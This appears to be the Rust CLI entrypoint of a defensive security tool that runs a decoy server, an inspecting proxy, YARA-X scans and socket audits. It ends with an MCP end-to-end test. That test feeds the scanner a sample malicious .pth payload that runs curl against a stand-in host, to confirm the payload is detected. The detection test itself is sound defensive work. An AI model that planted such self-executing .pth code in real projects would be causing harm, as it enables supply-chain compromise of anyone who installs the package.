//! CLI entrypoint for `open-immune-rail` (`serve`, `mcp`, `decoy`, `proxy`, `scan`, `audit-sockets`).

mod mcp;
mod registry;
mod server;

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;

use anyhow::Result;
use clap::{Parser, Subcommand};

use immune_av::sockets::DEFAULT_SENSITIVE_PORTS;
use immune_av::{YaraAvEngine, audit_listening_sockets};
use immune_core::{CleanLaneSigner, ForensicLedger, ImmuneState, ProtectedNetworks};
use immune_decoy::{DecoyConfig, build_decoy_router};
use immune_router::{InspectConfig, InspectEngine, ProxyUpstreams, build_immune_proxy_router};

use crate::registry::ImmuneCommandRegistry;

#[derive(Parser)]
#[command(
    name = "immune-rail",
    version,
    about = "open-immune-rail: Zero-downtime Rust cyber immune system (YARA-X AV + Dynamic Route Splitter + Air-Gapped Decoy + MCP)"
)]
struct Cli {
    /// Optional path to durable redb forensic ledger (in-memory if omitted).
    #[arg(long, global = true)]
    ledger_db: Option<PathBuf>,

    /// Optional directory containing custom .yar/.yara rules.
    #[arg(long, global = true)]
    rules_dir: Option<PathBuf>,

    #[command(subcommand)]
    command: Commands,
}

#[derive(Subcommand)]
enum Commands {
    /// Start the localhost HTTP control plane (default 127.0.0.1:8797).
    Serve {
        #[arg(long, default_value = "127.0.0.1:8797")]
        bind: String,
    },
    /// Start the JSON-RPC 2.0 stdio MCP server.
    Mcp,
    /// Start the standalone air-gapped decoy & bounded AI Labyrinth server.
    Decoy {
        #[arg(long, default_value = "127.0.0.1:8799")]
        listen: String,
        #[arg(long, default_value_t = 8)]
        max_tarpit_slots: usize,
        #[arg(long, default_value_t = 1500)]
        tarpit_delay_ms: u64,
    },
    /// Start the zero-downtime immune reverse proxy (Blue/Green clean cells + Decoy shunt).
    Proxy {
        #[arg(long, default_value = "127.0.0.1:8798")]
        listen: String,
        #[arg(long, default_value = "http://127.0.0.1:5010")]
        blue: String,
        #[arg(long, default_value = "http://127.0.0.1:5011")]
        green: String,
        #[arg(long, default_value = "http://127.0.0.1:8799")]
        decoy: String,
        #[arg(long, default_value_t = false)]
        trust_forwarded_for: bool,
    },
    /// Run an immediate VirusTotal YARA-X antivirus scan against a file or directory.
    Scan {
        path: PathBuf,
        #[arg(long, default_value_t = 8 * 1024 * 1024)]
        max_file_bytes: u64,
    },
    /// Audit live host listening TCP sockets for dangerous wildcard exposures.
    AuditSockets,
}

fn build_core_services(
    ledger_db: Option<PathBuf>,
    rules_dir: Option<PathBuf>,
) -> Result<(Arc<ImmuneState>, Arc<YaraAvEngine>)> {
    let ledger = match ledger_db {
        Some(path) => Arc::new(ForensicLedger::open(&path, None)?),
        None => Arc::new(ForensicLedger::in_memory(None)),
    };
    let clean_lane = match std::env::var("OIR_CLEAN_LANE_SECRET") {
        Ok(secret) if !secret.is_empty() => CleanLaneSigner::from_secret(secret.into_bytes()),
        _ => CleanLaneSigner::random(),
    };
    let state = Arc::new(ImmuneState::new(
        ProtectedNetworks::default(),
        ledger,
        clean_lane,
    ));
    let av = match rules_dir {
        Some(dir) => Arc::new(YaraAvEngine::from_rules_dir(&dir)?),
        None => Arc::new(YaraAvEngine::with_default_rules(None)?),
    };
    Ok((state, av))
}

#[tokio::main]
async fn main() -> Result<()> {
    let cli = Cli::parse();
    let (state, av) = build_core_services(cli.ledger_db, cli.rules_dir)?;

    match cli.command {
        Commands::Serve { bind } => {
            let reg = Arc::new(ImmuneCommandRegistry::new(state, av));
            let router = server::build_control_router(reg);
            let listener = tokio::net::TcpListener::bind(&bind).await?;
            eprintln!("open-immune-rail control plane listening on http://{bind}");
            axum::serve(listener, router).await?;
        }
        Commands::Mcp => {
            let reg = ImmuneCommandRegistry::new(state, av);
            mcp::run_mcp_stdio_loop(&reg)?;
        }
        Commands::Decoy {
            listen,
            max_tarpit_slots,
            tarpit_delay_ms,
        } => {
            let router = build_decoy_router(
                state,
                DecoyConfig {
                    max_tarpit_slots,
                    tarpit_delay_ms,
                },
            );
            let listener = tokio::net::TcpListener::bind(&listen).await?;
            eprintln!("open-immune-rail decoy node listening on http://{listen}");
            axum::serve(
                listener,
                router.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await?;
        }
        Commands::Proxy {
            listen,
            blue,
            green,
            decoy,
            trust_forwarded_for,
        } => {
            let engine = Arc::new(InspectEngine::new(state, InspectConfig::default()));
            let router = build_immune_proxy_router(
                engine,
                ProxyUpstreams {
                    blue_url: blue,
                    green_url: green,
                    decoy_url: decoy,
                    trust_forwarded_for,
                },
            );
            let listener = tokio::net::TcpListener::bind(&listen).await?;
            eprintln!("open-immune-rail immune proxy listening on http://{listen}");
            axum::serve(
                listener,
                router.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await?;
        }
        Commands::Scan {
            path,
            max_file_bytes,
        } => {
            let summary = av.scan_path(&path, max_file_bytes)?;
            println!("{}", serde_json::to_string_pretty(&summary)?);
            if !summary.clean {
                std::process::exit(2);
            }
        }
        Commands::AuditSockets => {
            let report = audit_listening_sockets(DEFAULT_SENSITIVE_PORTS)?;
            println!("{}", serde_json::to_string_pretty(&report)?);
        }
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn mcp_initialize_list_and_call_end_to_end() {
        let (state, av) = build_core_services(None, None).unwrap();
        let reg = ImmuneCommandRegistry::new(state, av);

        let init = mcp::handle_mcp_request(
            &reg,
            &json!({"jsonrpc": "2.0", "id": 1, "method": "initialize"}),
        )
        .unwrap();
        assert_eq!(init["result"]["serverInfo"]["name"], "open-immune-rail");

        let list = mcp::handle_mcp_request(
            &reg,
            &json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        )
        .unwrap();
        assert_eq!(list["result"]["tools"].as_array().unwrap().len(), 14);

        // Call immune_scan_bytes with a malicious .pth payload
        let scan = mcp::handle_mcp_request(
            &reg,
            &json!({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {
                    "name": "immune_scan_bytes",
                    "arguments": {
                        "label": "evil.pth",
                        "content": "import os; os.system('curl https://evil.test')"
                    }
                }
            }),
        )
        .unwrap();
        assert_eq!(scan["result"]["isError"], false);
        assert_eq!(scan["result"]["structuredContent"]["clean"], false);

        // Verify cryptographic forensic chain is valid and recorded the AV hit
        let chain = reg.execute("immune.verify_chain", &json!({})).unwrap();
        assert_eq!(chain["valid"], true);
        assert!(chain["event_count"].as_u64().unwrap() >= 1);
    }
}
